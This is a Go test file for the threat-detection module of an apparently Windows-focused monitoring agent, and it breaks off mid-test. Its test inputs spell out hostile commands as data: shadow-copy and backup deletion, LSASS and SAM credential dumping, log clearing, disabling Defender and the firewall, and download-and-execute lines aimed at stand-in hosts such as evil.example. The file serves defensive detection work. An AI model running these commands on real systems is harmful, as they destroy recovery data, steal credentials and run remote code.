package agent

import (
	"crypto/sha256"
	"encoding/base64"
	"fmt"
	"math/rand"
	"os"
	"path/filepath"
	"regexp"
	"strings"
	"testing"
	"time"
	"unicode/utf16"

	"github.com/zigorminsk-debug/dashboard-client/internal/report"
)

func encPS(s string) string {
	u := utf16.Encode([]rune(s))
	b := make([]byte, len(u)*2)
	for i, v := range u {
		b[i*2], b[i*2+1] = byte(v), byte(v>>8)
	}
	return base64.StdEncoding.EncodeToString(b)
}

func TestMatchCmd(t *testing.T) {
	hit := map[string]string{
		`vssadmin.exe Delete Shadows /All /Quiet`:                                                                                  "shadow-delete",
		`vssadmin delete shadows /all /shadow={3f2504e0-4f89-11d3-9a0c-0305e82c3301} /quiet`:                                       "shadow-delete",
		`vssadmin delete shadows /for=C: /oldest /quiet`:                                                                           "shadow-delete",
		`powershell Get-WmiObject Win32_ShadowCopy | ForEach-Object { $_.Delete() } # ID='{3f2504e0-4f89-11d3-9a0c-0305e82c3301}'`: "shadow-ps",
		`"C:\Windows\system32\vssadmin.exe" resize shadowstorage /for=c: /on=c: /maxsize=401MB`:                                    "shadow-delete",
		`wmic shadowcopy delete /nointeractive`:                                                                                    "shadow-wmic",
		`powershell Get-WmiObject Win32_Shadowcopy | ForEach-Object {$_.Delete();}`:                                                "shadow-ps",
		`bcdedit /set {default} recoveryenabled No`:                                                                                "recovery-off",
		`bcdedit.exe /set {default} bootstatuspolicy ignoreallfailures`:                                                            "recovery-off",
		`wbadmin delete catalog -quiet`:                                                                                            "backup-delete",
		`fsutil usn deletejournal /D C:`:                                                                                           "usn-delete",
		`procdump64.exe -accepteula -ma lsass.exe lsass.dmp`:                                                                       "cred-lsass",
		`rundll32.exe C:\windows\System32\comsvcs.dll, MiniDump 624 C:\temp\l.dmp full`:                                            "cred-lsass",
		`reg save HKLM\SAM C:\temp\sam.save`:                                                                                       "cred-hive",
		`ntdsutil "ac i ntds" "ifm" "create full c:\temp" q q`:                                                                     "cred-ntds",
		`wevtutil cl Security`:                                                                                                     "log-clear",
		`powershell Set-MpPreference -DisableRealtimeMonitoring $true`:                                                             "av-off",
		`powershell Add-MpPreference -ExclusionPath C:\ProgramData\x`:                                                              "av-exclusion",
		`netsh advfirewall set allprofiles state off`:                                                                              "fw-off",
		`powershell -nop -c "IEX (New-Object Net.WebClient).DownloadString('http://x/a')"`:                                         "dl-exec",
		`certutil -urlcache -split -f http://1.2.3.4/a.exe a.exe`:                                                                  "certutil-dl",
		`mshta http://evil/a.hta`:                                                                                                  "mshta",
		`regsvr32 /s /n /u /i:http://evil/a.sct scrobj.dll`:                                                                        "regsvr32",
		`C:\Users\Public\svc.exe -o stratum+tcp://pool.minexmr.com:4444 -u 4xyz`:                                                   "miner-cmd",
		`x.exe --donate-level 1 -o 1.2.3.4:3333`:                                                                                   "miner-cmd",
		// an encoded command that downloads and runs code
		`powershell.exe -NoP -W Hidden -enc ` + encPS(`IEX (New-Object Net.WebClient).DownloadString('http://e/x')`): "dl-exec",
	}
	for cmd, id := range hit {
		r := matchCmd(cmd)
		if r == nil || r.id != id {
			t.Errorf("%s: %+v, want %s", cmd, r, id)
		}
	}
	for _, cmd := range []string{
		`vssadmin list shadows`, `vssadmin create shadow /for=C:`, `wmic shadowcopy list brief`, `bcdedit /enum`,
		// a backup script deletes its own copy by ID (1.0.48)
		`vssadmin delete shadows /shadow={3f2504e0-4f89-11d3-9a0c-0305e82c3301} /quiet`,
		`wmic shadowcopy where "ID='{3F2504E0-4F89-11D3-9A0C-0305E82C3301}'" delete`,
		`powershell Get-WmiObject Win32_ShadowCopy | Where-Object { $_.ID -eq '{3f2504e0-4f89-11d3-9a0c-0305e82c3301}' } | ForEach-Object { $_.Delete() }`,
		`wbadmin start backup -backupTarget:E: -include:C: -quiet`, `wevtutil qe System /c:5`, `certutil -hashfile a.exe SHA256`,
		`powershell -EncodedCommand ` + encPS(`Get-Service | Where-Object {$_.Status -eq 'Running'}`),
		`powershell Get-MpPreference`, `"C:\Program Files\7-Zip\7z.exe" a backup.7z D:\Data`, `svchost.exe -k netsvcs -p`, ``,
	} {
		if r := matchCmd(cmd); r != nil {
			t.Errorf("%s: false positive %s", cmd, r.id)
		}
	}
	for _, c := range []struct{ in, secret string }{
		{`net use Z: \\srv\share Pa$$w0rd /user:DOM\bob`, "Pa$$w0rd"},
		{`net.exe use \\10.0.0.5\c$ "my pass" /user:admin`, "my pass"},
		{`sqlcmd -S . -U sa -P Qwerty1 -Q "select 1"`, "Qwerty1"},
		{`app.exe Server=db;User Id=sa;Password=TopSecret;`, "TopSecret"},
		{`curl -H token=abc123def https://x`, "abc123def"},
	} {
		if m := maskSecrets(c.in); strings.Contains(m, c.secret) {
			t.Errorf("not masked: %s", m)
		}
	}
	if m := maskSecrets(`net use Z: \\srv\share /user:DOM\bob`); !strings.Contains(m, `/user:DOM\bob`) {
		t.Errorf("no password, nothing to mask: %s", m)
	}
	if m := maskSecrets(`net use \\srv\c$ /user:admin -p:Secret123 && x.exe --password "a b" ftp://u:pw@host/x`); strings.Contains(m, "Secret123") || strings.Contains(m, `"a b"`) || strings.Contains(m, ":pw@") {
		t.Errorf("not masked: %s", m)
	}
}

// The agent's own PowerShell scripts must not look like attacks (they run
// with -EncodedCommand and appear in the process-creation log).
func TestOwnScriptsAreNotThreats(t *testing.T) {
	files, _ := filepath.Glob("*_windows.go")
	if len(files) == 0 {
		t.Skip("no sources")
	}
	re := regexp.MustCompile("(?s)const (ps\\w+) = `(.*?)`")
	n := 0
	for _, f := range files {
		b, err := os.ReadFile(f)
		if err != nil {
			t.Fatal(err)
		}
		for _, m := range re.FindAllStringSubmatch(string(b), -1) {
			n++
			if r := matchCmd(m[2]); r != nil {
				t.Errorf("%s %s matches rule %s", f, m[1], r.id)
			}
			cmd := `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -EncodedCommand ` + encPS(m[2])
			if r := matchCmd(cmd); r != nil {
				t.Errorf("%s %s (encoded) matches rule %s", f, m[1], r.id)
			}
		}
	}
	if n < 3 {
		t.Fatalf("only %d scripts found", n)
	}
}

func TestParseThreat(t *testing.T) {
	out := strings.Join([]string{
		"NCPU\tn=4",
		"P\tpid=100\tppid=4\tname=svchost.exe\tpath=C:\\Windows\\System32\\svchost.exe\tcpu=12.5\tmem=20\tstart=2026-11-29T08:00:00.0000000Z\tcmd=svchost.exe -k netsvcs",
		"L\t100\t445",
		"C\t100\tEstablished\t445\t192.168.1.20\t50123",
		"C\t200\tSynSent\t50000\t8.8.8.8\t80",
		"NS\tTCP    192.168.1.5:49158    52.1.2.3:443    ESTABLISHED     300",
		"NS\tTCP    0.0.0.0:3389    0.0.0.0:0    LISTENING     900",
		"CT\tn=4",
		"NET\tbs=123456789012345\tbr=10\tps=1000\tpr=5",
		"CMD\tt=2026-11-29T08:01:00Z\tpid=500\tppid=400\tproc=C:\\Windows\\System32\\vssadmin.exe\tcmd=vssadmin delete shadows /all /quiet\tuser=DOM\\bob\tsrc=4688",
		"DEF\tt=2026-11-29T08:02:00Z\tid=5001\tdetail=Real-time protection disabled",
		"STOP\tt=2026-11-29T08:03:00Z\tname=Veeam Backup Service",
		"AR\tk=LM:Updater\tv=C:/Update/u.exe",
		"AR\tk=file:C:/Users/bob/Startup/payload.lnk\tv=C:/Users/bob/Startup/payload.lnk",
		"AR\tok=1",
		"END",
	}, "\r\n")
	r := parseThreat(out, time.Now())
	if r.NumCPU != 4 || len(r.Procs) != 1 || r.Procs[0].CPUSec != 12.5 || r.Procs[0].Start.IsZero() {
		t.Fatalf("procs: %+v", r)
	}
	if len(r.Conns) != 3 || r.Conns[1].State != "syn" || r.Conns[2].RemoteIP != "52.1.2.3" || r.Conns[2].PID != 300 || !r.Listen[100][445] || !r.Listen[900][3389] {
		t.Fatalf("conns: %+v %+v", r.Conns, r.Listen)
	}
	if !r.NetOK || r.BytesOut != 123456789012345 || r.PktOut != 1000 || r.ConnTotal != 4 {
		t.Fatalf("net: %+v", r)
	}
	if len(r.Cmds) != 1 || r.Cmds[0].PID != 500 || r.Cmds[0].User != `DOM\bob` || len(r.Defender) != 1 || len(r.Stops) != 1 {
		t.Fatalf("events: %+v %+v %+v", r.Cmds, r.Defender, r.Stops)
	}
	if !r.AutorunsOK || len(r.Autoruns) != 2 || r.Autoruns["LM:Updater"] != "C:/Update/u.exe" {
		t.Fatalf("autoruns: ok=%v %+v", r.AutorunsOK, r.Autoruns)
	}
}

func TestThreatMonitorRules(t *testing.T) {
	tm := newThreatMonitor("")
	tm.selfPID, tm.sysRoot, tm.selfExe = 1, `C:\Windows`, `c:\program files\netmonitor agent\netmonitoragent.exe`
	t0 := time.Date(2026, 11, 29, 10, 0, 0, 0, time.UTC)
	tm.st.Started = t0.Add(-48 * time.Hour) // the agent has been watching for two days
	tm.st.Seen[`c:\program files\microsoft sql server\sqlservr.exe`] = [2]int64{tm.st.Started.Unix(), tm.st.Started.Unix()}
	start := t0.Add(-time.Hour)
	mk := func(i int, cpuSec float64, bytes uint64) *threatRaw {
		at := t0.Add(time.Duration(i) * threatEvery)
		r := &threatRaw{At: at, NumCPU: 4, Listen: map[int]map[int]bool{10: {445: true}}, NetOK: true,
			BytesOut: bytes, BytesIn: bytes / 10, PktOut: bytes / 1000, PktIn: bytes / 1000}
		r.Procs = []rawProc{
			{PID: 10, Name: "System", CPUSec: 1, Start: start},
			{PID: 20, Name: "xmrig.exe", Path: `C:\Users\bob\AppData\Roaming\xmrig.exe`, CPUSec: cpuSec, Start: start},
			{PID: 21, Name: "svchost.exe", Path: `C:\Users\Public\svchost.exe`, Start: start},
			{PID: 22, Name: "upd.exe", Path: `C:\ProgramData\upd\upd.exe`, CPUSec: cpuSec, Start: start},
			{PID: 23, Name: "sqlservr.exe", Path: `C:\Program Files\Microsoft SQL Server\sqlservr.exe`, CPUSec: cpuSec, Start: start},
			{PID: 24, Name: "bot.exe", Path: `C:\Windows\Temp\bot.exe`, Start: start},
			{PID: 25, Name: "worm.exe", Path: `C:\Windows\Temp\worm.exe`, Start: start},
			{PID: 26, Name: "powershell.exe", PPID: 1, Path: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, Cmd: `powershell -EncodedCommand ` + encPS("mimikatz"), Start: start},
			{PID: 27, Name: "cmd.exe", PPID: 400, Path: `C:\Windows\System32\cmd.exe`, Cmd: `cmd /c vssadmin delete shadows /all /quiet`, Start: at.Add(-time.Minute)},
			{PID: 28, Name: "spam.exe", Path: `C:\Users\bob\AppData\Local\spam.exe`, Start: start},
			{PID: 29, Name: "miner2.exe", Path: `D:\tools\m.exe`, Start: start},
		}
		r.Conns = append(r.Conns, rawConn{PID: 10, State: "est", LocalPort: 445, RemoteIP: "192.168.1.5", RemotePort: 50000}) // incoming SMB
		for k := 0; k < 120; k++ {
			r.Conns = append(r.Conns, rawConn{PID: 24, State: "syn", LocalPort: 40000 + k, RemoteIP: "203.0.113.7", RemotePort: 80})
		}
		for k := 0; k < 35; k++ {
			r.Conns = append(r.Conns, rawConn{PID: 25, State: "syn", LocalPort: 41000 + k, RemoteIP: fmt.Sprintf("192.168.1.%d", 10+k), RemotePort: 445})
		}
		for k := 0; k < 25; k++ {
			r.Conns = append(r.Conns, rawConn{PID: 28, State: "est", LocalPort: 42000 + k, RemoteIP: fmt.Sprintf("198.51.100.%d", k+1), RemotePort: 25})
		}
		r.Conns = append(r.Conns, rawConn{PID: 29, State: "est", LocalPort: 43000, RemoteIP: "198.51.100.200", RemotePort: 14444})
		return r
	}
	// interval 0: baseline; then 3 intervals at 50% of all cores (600 CPU-seconds / 300 s / 4 cores)
	for i := 0; i <= 3; i++ {
		raw := mk(i, float64(i)*600, uint64(1e9)+uint64(i)*uint64(375e6))
		if i == 1 {
			raw.Cmds = []rawCmd{
				{Time: raw.At.Add(-2 * time.Minute), PID: 500, PPID: 400, Proc: `C:\Windows\System32\vssadmin.exe`, Cmd: `vssadmin delete shadows /all /quiet`, User: `DOM\bob`, Src: "4688"},
				{Time: raw.At.Add(-time.Minute), PID: 501, PPID: 1, Proc: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, Cmd: `powershell -enc ` + encPS("mimikatz"), Src: "4688"}, // own child
				{Time: raw.At.Add(-time.Minute), PID: 502, PPID: 400, Proc: `C:\Temp\xmrig.exe`, Src: "4688"},
			}
			raw.Defender = []rawEvent{{Time: raw.At.Add(-time.Minute), ID: 5001, Detail: "RTP off"}}
			raw.Stops = []rawEvent{{Detail: "Veeam Backup Service"}, {Detail: "SQL Server (MSSQLSERVER)"}, {Detail: "Служба теневого копирования тома"}, {Detail: "Print Spooler"}}
		}
		tm.update(raw, 7, raw.At)
	}
	keys := map[string]report.ThreatFinding{}
	for _, f := range tm.findings() {
		keys[strings.SplitN(f.Key, ":", 2)[0]] = f
		if f.Kind == "credential" {
			t.Errorf("own script reported: %+v", f)
		}
	}
	want := map[string]string{"miner": "critical", "masq": "critical", "hotcpu": "warning", "syn": "warning", "scan": "warning", "spam": "warning", "pool": "warning",
		"shadow-delete": "critical", "miner-start": "critical", "def5001": "warning", "stops": "warning"}
	for k, sev := range want {
		f, ok := keys[k]
		if !ok {
			t.Errorf("no finding %s; have %v", k, keysOf(keys))
			continue
		}
		if f.Sev != sev {
			t.Errorf("%s: sev %s, want %s", k, f.Sev, sev)
		}
	}
	if f := keys["hotcpu"]; f.Proc != "upd.exe" {
		t.Errorf("hot CPU must be the program from ProgramData, not SQL Server: %+v", f)
	}
	if f := keys["syn"]; f.Kind != "ddos" {
		t.Errorf("one target: %+v", f)
	}
	if f := keys["stops"]; !strings.Contains(f.Detail, "Veeam") || strings.Contains(f.Detail, "Print Spooler") {
		t.Errorf("stops: %+v", f)
	}
	// the shadow-copy command is both in 4688 and among the running processes: reported once per source
	n := 0
	for _, f := range tm.findings() {
		if f.Kind == "ransomware" {
			n++
		}
	}
	if n < 1 || n > 2 {
		t.Errorf("ransomware events: %d", n)
	}
	a := tm.activity
	if a == nil || a.Interval != 300 || !a.NetOK || a.OutMbps != 10 || a.SynSent != 155 || a.FileChanges != 7 || a.RemoteIPs != 26 {
		t.Fatalf("activity: %+v", a)
	}
	if len(a.CPUTop) == 0 || a.CPUTop[0].CPU != 50 || len(a.NetTop) == 0 || a.NetTop[0].Name != "spam.exe" {
		t.Errorf("tops: %+v %+v", a.CPUTop, a.NetTop)
	}
	// the top process must carry the addresses its connections go to (1.0.125)
	if len(a.NetTop[0].RemoteAddrs) != 5 || !strings.HasSuffix(a.NetTop[0].RemoteAddrs[0], ":25") {
		t.Errorf("net top addrs: %+v", a.NetTop[0].RemoteAddrs)
	}
	// events stay one day, states disappear with the process
	before := len(tm.events)
	raw := mk(4, 2400, 3e9)
	raw.Procs = raw.Procs[:1]
	raw.Conns = nil
	tm.update(raw, 0, raw.At)
	if len(tm.states) != 0 || len(tm.events) != before {
		t.Errorf("states %d events %d (was %d)", len(tm.states), len(tm.events), before)
	}
	// a flood of small packets: 60 000 packets/s of 64 bytes
	fl := mk(5, 0, 0)
	fl.Procs, fl.Conns = fl.Procs[:1], nil
	fl.BytesOut, fl.PktOut, fl.BytesIn, fl.PktIn = 3e9+64*60000*300, 3e6+60000*300, 3e8, 3e6
	tm.update(fl, 0, fl.At)
	if len(tm.states) != 1 || tm.states[0].Key != "flood" || tm.states[0].Kind != "ddos" {
		t.Errorf("flood: %+v", tm.states)
	}
	tm.update(mk(6, 0, 3e9), 0, raw.At.Add(25*time.Hour))
	for _, e := range tm.events {
		if e.Kind == "ransomware" {
			t.Errorf("old event kept: %+v", e)
		}
	}
}

func keysOf(m map[string]report.ThreatFinding) []string {
	var out []string
	for k := range m {
		out = append(out, k)
	}
	return out
}

func TestTopAddrs(t *testing.T) {
	m := map[string]int{"198.51.100.2:25": 1, "198.51.100.1:25": 1, "203.0.113.7:80": 40}
	got := topAddrs(m, 5)
	want := []string{"203.0.113.7:80 ×40", "198.51.100.1:25", "198.51.100.2:25"}
	if len(got) != len(want) {
		t.Fatalf("topAddrs: %v, want %v", got, want)
	}
	for i := range want {
		if got[i] != want[i] {
			t.Errorf("topAddrs[%d] = %q, want %q", i, got[i], want[i])
		}
	}
	if len(topAddrs(m, 2)) != 2 {
		t.Errorf("limit ignored: %v", topAddrs(m, 2))
	}
	if a := netAddr("2001:db8::1", 443); a != "[2001:db8::1]:443" {
		t.Errorf("netAddr v6 = %q", a)
	}
	if a := netAddr("10.0.0.1", 445); a != "10.0.0.1:445" {
		t.Errorf("netAddr v4 = %q", a)
	}
}

func TestMasqueradeAndUserDir(t *testing.T) {
	root := `C:\Windows`
	for _, c := range []struct {
		name, path string
		want       bool
	}{
		{"svchost.exe", `C:\Windows\System32\svchost.exe`, false},
		{"svchost.exe", `C:\Windows\svchost.exe`, true},
		{"lsass.exe", `C:\Users\Public\lsass.exe`, true},
		{"explorer.exe", `C:\Windows\explorer.exe`, false},
		{"explorer.exe", `C:\Temp\explorer.exe`, true},
		{"scvhost.exe", `C:\Windows\System32\scvhost.exe`, true},
		{"WmiPrvSE.exe", `C:\Windows\System32\wbem\WmiPrvSE.exe`, false},
		{"svchost.exe", "", false},
		{"notepad.exe", `C:\Temp\notepad.exe`, false},
	} {
		if got := masquerade(c.name, c.path, root); got != c.want {
			t.Errorf("%s %s: %v", c.name, c.path, got)
		}
	}
	for p, want := range map[string]bool{
		`C:\Users\bob\AppData\Local\Temp\a.exe`: true, `C:\ProgramData\x.exe`: true, `C:\ProgramData\Microsoft\Windows Defender\Platform\MsMpEng.exe`: false,
		`C:\Program Files\App\a.exe`: false, `C:\Users\Public\a.exe`: true, `C:\Windows\Temp\a.exe`: true, ``: false,
	} {
		if userDir(p) != want {
			t.Errorf("userDir(%s) != %v", p, want)
		}
	}
}

func TestScanRansomContent(t *testing.T) {
	dir := t.TempDir()
	now := time.Now()
	rnd := rand.New(rand.NewSource(1))
	random := func(n int) []byte { b := make([]byte, n); rnd.Read(b); return b }
	// healthy documents and an old encrypted-looking file
	os.WriteFile(filepath.Join(dir, "ok.docx"), append([]byte("PK\x03\x04"), random(2000)...), 0o644)
	os.WriteFile(filepath.Join(dir, "ok.pdf"), append([]byte("%PDF-1.7\n"), make([]byte, 2000)...), 0o644)
	old := filepath.Join(dir, "old.xlsx")
	os.WriteFile(old, random(2000), 0o644)
	os.Chtimes(old, now.Add(-time.Hour), now.Add(-time.Hour))
	if r, n := scanRansom(dir, now); r != nil || n != 2 {
		t.Fatalf("clean folder: %+v %d", r, n)
	}
	// three recently encrypted documents
	for i := 0; i < 3; i++ {
		os.WriteFile(filepath.Join(dir, fmt.Sprintf("doc%d.docx", i)), random(3000), 0o644)
	}
	r, n := scanRansom(dir, now)
	if r == nil || r.Garbled != 3 || len(r.GarbledSamples) != 3 || n != 5 {
		t.Fatalf("garbled: %+v %d", r, n)
	}
	// unknown family: 20 files with the same appended extension
	dir2 := t.TempDir()
	for i := 0; i < 20; i++ {
		os.WriteFile(filepath.Join(dir2, fmt.Sprintf("report%d.xlsx.k8j2d", i)), []byte("x"), 0o644)
	}
	os.WriteFile(filepath.Join(dir2, "a.docx.bak"), []byte("x"), 0o644)
	r, _ = scanRansom(dir2, now)
	if r == nil || r.NewExt != "k8j2d" || r.NewExtFiles != 20 || r.Garbled != 0 {
		t.Fatalf("new extension: %+v", r)
	}
}

func TestThreatNotesAndFilter(t *testing.T) {
	now := time.Now()
	st := &secLogState{Shadows: -1}
	miner := report.ThreatFinding{Key: "miner:c:\\x\\xmrig.exe", Kind: "miner", Sev: "critical", Title: "майнер", Proc: "xmrig.exe", Path: `C:\x\xmrig.exe`, Time: now}
	shadow := report.ThreatFinding{Key: "shadow-delete:1", Kind: "ransomware", Sev: "critical", Title: "удаление теневых копий", Cmd: "vssadmin delete shadows", Path: `C:\x\vssadmin.exe`, Event: true, Time: now.Add(-time.Minute)}
	filters := []report.SecFilter{{Kind: "threat", Match: `C:\x\*`}}
	r := &report.SecReport{At: now, Shadows: -1, Threats: []report.ThreatFinding{miner, shadow}}
	e := secNotes(r, report.SecSettings{Filters: filters}, st, now)
	if len(e) != 2 {
		t.Fatalf("entries: %+v", e)
	}
	for _, x := range e {
		hidden := x.Hidden != ""
		if strings.Contains(x.Text, "теневых") == hidden {
			t.Errorf("ransomware must not be hidden, the miner must: %+v", x)
		}
	}
	if e := secNotes(r, report.SecSettings{}, st, now.Add(time.Minute)); len(e) != 0 {
		t.Errorf("repeated: %+v", e)
	}
	if n := report.FilterSecReport(r, filters); n != 1 || len(r.Threats) != 1 || r.Threats[0].Kind != "ransomware" {
		t.Errorf("filter: %d %+v", n, r.Threats)
	}
}

// «Лечение угрозы» (1.0.90): which findings are treatable, and a file that
// runs again after the treatment gives one «healfail» event — then the
// record is consumed; a record older than a day is not blamed.
func TestHealTargetsAndHealFail(t *testing.T) {
	tm := newThreatMonitor("")
	tm.selfPID, tm.sysRoot = 1, `C:\Windows`
	t0 := time.Date(2026, 12, 8, 10, 0, 0, 0, time.UTC)
	path := `C:\Users\bob\AppData\Roaming\xmrig.exe`
	lp := strings.ToLower(path)
	start := t0.Add(-time.Hour)
	mkRaw := func(at time.Time) *threatRaw {
		r := &threatRaw{At: at, NumCPU: 4, NetOK: true}
		r.Procs = []rawProc{{PID: 20, Name: "xmrig.exe", Path: path, CPUSec: 900, Start: start}}
		return r
	}
	tm.update(mkRaw(t0), 0, t0)
	if tg := tm.healTargets(); len(tg) != 1 || tg[0].PID != 20 || tg[0].Path != path {
		t.Fatalf("healTargets: %+v", tg)
	}
	tm.markHealed([]string{path})
	if tm.st.Healed[lp] == 0 {
		t.Fatal("markHealed: no record")
	}
	// treated 10 minutes ago (record set explicitly — markHealed stamps
	// time.Now, while the snapshots are simulated), the file runs again
	tm.st.Healed[lp] = t0.Add(-10 * time.Minute).Unix()
	at := t0.Add(15 * time.Minute)
	tm.update(mkRaw(at), 0, at)
	fails := 0
	for _, e := range tm.events {
		if e.Kind != "healfail" {
			continue
		}
		fails++
		if e.Path != path || e.Sev != "critical" || e.PID != 20 {
			t.Errorf("healfail: %+v", e)
		}
	}
	if fails != 1 {
		t.Fatalf("healfail events: %d", fails)
	}
	countFail := func() int {
		n := 0
		for _, e := range tm.events {
			if e.Kind == "healfail" {
				n++
			}
		}
		return n
	}
	// consumed — the next snapshot must not add a second event (the first
	// one stays in the list of the last day)
	at2 := at.Add(5 * time.Minute)
	tm.update(mkRaw(at2), 0, at2)
	if n := countFail(); n != 1 {
		t.Fatalf("healfail repeated: %d events", n)
	}
	// a treatment older than a day: no blame, the record is pruned
	tm.st.Healed[lp] = at2.Add(-25 * time.Hour).Unix()
	at3 := at2.Add(5 * time.Minute)
	tm.update(mkRaw(at3), 0, at3)
	if n := countFail(); n != 1 {
		t.Fatalf("stale healfail: %d events", n)
	}
	if _, ok := tm.st.Healed[lp]; ok {
		t.Fatal("stale heal record must be pruned")
	}
}

// «Кто отключил службы»: the stopped-services event names the stop command
// from the process-creation log (4688 carries the user) and the last logon
// before the stops; without them it says so instead of naming nobody.
func TestStopsWho(t *testing.T) {
	at := time.Date(2026, 11, 29, 15, 40, 0, 0, time.UTC)
	mk := func(cmds []rawCmd, logon func(time.Time) (report.LogonEvent, bool)) report.ThreatFinding {
		tm := newThreatMonitor("")
		tm.logonBefore = logon
		r := &threatRaw{At: at, NumCPU: 4, NetOK: true}
		r.Stops = []rawEvent{
			{Time: at, ID: 7036, Detail: "Veeam Backup Service"},
			{Time: at, ID: 7036, Detail: "SQL Server (MSSQLSERVER)"},
			{Time: at, ID: 7036, Detail: "Служба теневого копирования тома"},
		}
		r.Cmds = cmds
		tm.update(r, 0, at)
		for _, f := range tm.findings() {
			if strings.HasPrefix(f.Key, "stops:") {
				return f
			}
		}
		t.Fatal("no stops event")
		return report.ThreatFinding{}
	}
	// a stop command a minute before the stops, with the user, plus the logon
	f := mk([]rawCmd{
		{Time: at.Add(-time.Minute), PID: 500, PPID: 400, Proc: `C:\Windows\System32\cmd.exe`,
			Cmd: `cmd /c net stop VeeamAgentMgr`, User: `DOM\ivanov`, Src: "4688"},
		{Time: at.Add(-40 * time.Minute), PID: 501, Proc: `C:\Temp\x.exe`,
			Cmd: `sc stop windefend`, User: `DOM\petr`, Src: "4688"}, // outside the window
	}, func(want time.Time) (report.LogonEvent, bool) {
		if want != at {
			t.Errorf("logonBefore: %v", want)
		}
		return report.LogonEvent{T: at.Add(-30 * time.Minute), User: `DOM\sergey`, Kind: "rdp", IP: "192.168.1.50"}, true
	})
	if !strings.Contains(f.Detail, `net stop VeeamAgentMgr`) || !strings.Contains(f.Detail, `DOM\ivanov`) {
		t.Errorf("stop command: %+v", f)
	}
	if strings.Contains(f.Detail, `DOM\petr`) {
		t.Errorf("a command outside the window must be ignored: %+v", f)
	}
	if !strings.Contains(f.Detail, "Последний вход") || !strings.Contains(f.Detail, `DOM\sergey`) || !strings.Contains(f.Detail, "RDP") {
		t.Errorf("logon: %+v", f)
	}
	// no command and no logon: the event says what is missing
	f = mk(nil, nil)
	if !strings.Contains(f.Detail, "не найти") {
		t.Errorf("no sources: %+v", f)
	}
}

// 1.0.127: цепочка «документ/браузер → шелл» — эксплойт ловится по контексту
// запуска, даже когда в самой команде нет kw-слов.
func TestExploitChain(t *testing.T) {
	if r := exploitRule(rawCmd{Proc: `C:\Windows\System32\cmd.exe`}, ""); r != nil {
		t.Fatalf("без родителя не цепочка: %+v", r)
	}
	if r := exploitRule(rawCmd{Proc: `C:\Program Files\Windows NT\Accessories\wordpad.exe`}, "winword.exe"); r != nil {
		t.Fatalf("не-shell ребёнок: %+v", r)
	}
	if r := exploitRule(rawCmd{Proc: `C:\Windows\System32\cmd.exe`}, "explorer.exe"); r != nil {
		t.Fatalf("неизвестный родитель: %+v", r)
	}
	if r := exploitRule(rawCmd{Proc: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`}, "winword.exe"); r == nil || r.sev != "critical" || r.kind != "exploit" {
		t.Fatalf("office→powershell: %+v", r)
	}
	if r := exploitRule(rawCmd{Proc: `C:\Windows\System32\mshta.exe`}, "chrome.exe"); r == nil || r.sev != "warning" {
		t.Fatalf("browser→mshta: %+v", r)
	}

	tm := newThreatMonitor("")
	tm.selfPID, tm.sysRoot, tm.selfExe = 1, `C:\Windows`, `c:\program files\netmonitor agent\netmonitoragent.exe`
	t0 := time.Date(2026, 11, 29, 10, 0, 0, 0, time.UTC)
	tm.st.Started = t0.Add(-48 * time.Hour)
	ps := `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
	evil := `powershell -nop -w hidden -c iex (iwr http://evil.example/a)`
	raw := &threatRaw{At: t0, NumCPU: 4, NetOK: true}
	raw.Procs = []rawProc{
		{PID: 400, Name: "WINWORD.EXE", Path: `C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE`, Start: t0.Add(-time.Hour)},
		{PID: 700, Name: "powershell.exe", PPID: 400, Path: ps, Cmd: evil, Start: t0},
		{PID: 401, Name: "chrome.exe", Path: `C:\Program Files\Google\Chrome\Application\chrome.exe`, Start: t0.Add(-time.Hour)},
		{PID: 701, Name: "mshta.exe", PPID: 401, Path: `C:\Windows\System32\mshta.exe`, Start: t0},
	}
	raw.Cmds = []rawCmd{{Time: t0, PID: 700, PPID: 400, Parent: `C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE`, Proc: ps, Cmd: evil, Src: "4688"}}
	tm.update(raw, 0, t0)
	// без событий — только live-путь: ребёнок берётся из живых процессов, родитель по PPID
	raw2 := &threatRaw{At: t0.Add(7 * time.Second), NumCPU: 4, NetOK: true, Procs: raw.Procs}
	tm.update(raw2, 0, raw2.At)

	var office, web *report.ThreatFinding
	for i := range tm.events {
		f := tm.events[i]
		if f.Kind != "exploit" {
			continue
		}
		if strings.Contains(f.Title, "winword.exe") {
			office = &tm.events[i]
		}
		if strings.Contains(f.Title, "chrome.exe") {
			web = &tm.events[i]
		}
	}
	if office == nil || office.Sev != "critical" {
		t.Fatalf("office chain: %+v", office)
	}
	if web == nil || web.Sev != "warning" {
		t.Fatalf("browser chain (live, по PPID): %+v", web)
	}
}

// 1.0.127: новые записи автозагрузки (persist). Первый снимок — база; сбой
// скрипта не должен выглядеть как «всё исчезло».
func TestAutorunPersist(t *testing.T) {
	tm := newThreatMonitor("")
	tm.selfPID, tm.sysRoot, tm.selfExe = 1, `C:\Windows`, `c:\program files\netmonitor agent\netmonitoragent.exe`
	t0 := time.Date(2026, 11, 29, 10, 0, 0, 0, time.UTC)
	tm.st.Started = t0.Add(-48 * time.Hour)
	persist := func() []report.ThreatFinding {
		var out []report.ThreatFinding
		for _, f := range tm.events {
			if f.Kind == "persist" {
				out = append(out, f)
			}
		}
		return out
	}
	// первый полный снимок — база, находок нет
	raw := &threatRaw{At: t0, NumCPU: 4, NetOK: true, AutorunsOK: true,
		Autoruns: map[string]string{"LM:Updater": "C:/Update/u.exe"}}
	tm.update(raw, 0, t0)
	if n := len(persist()); n != 0 {
		t.Fatalf("база: %d находок", n)
	}
	if !tm.st.AutorunsSeen || len(tm.st.Autoruns) != 1 {
		t.Fatalf("база не записана: %+v", tm.st.Autoruns)
	}
	// появилась новая запись → предупреждение
	t1 := t0.Add(7 * time.Second)
	raw1 := &threatRaw{At: t1, NumCPU: 4, NetOK: true, AutorunsOK: true,
		Autoruns: map[string]string{"LM:Updater": "C:/Update/u.exe", "CU:evil": "C:/Users/bob/e.exe"}}
	tm.update(raw1, 0, t1)
	if p := persist(); len(p) != 1 || p[0].Sev != "warning" || !strings.Contains(p[0].Title, "evil") {
		t.Fatalf("новая запись: %+v", p)
	}
	// сбой скрипта (нет ok=1) — состояние не трогаем, новых тревог нет
	t2 := t1.Add(7 * time.Second)
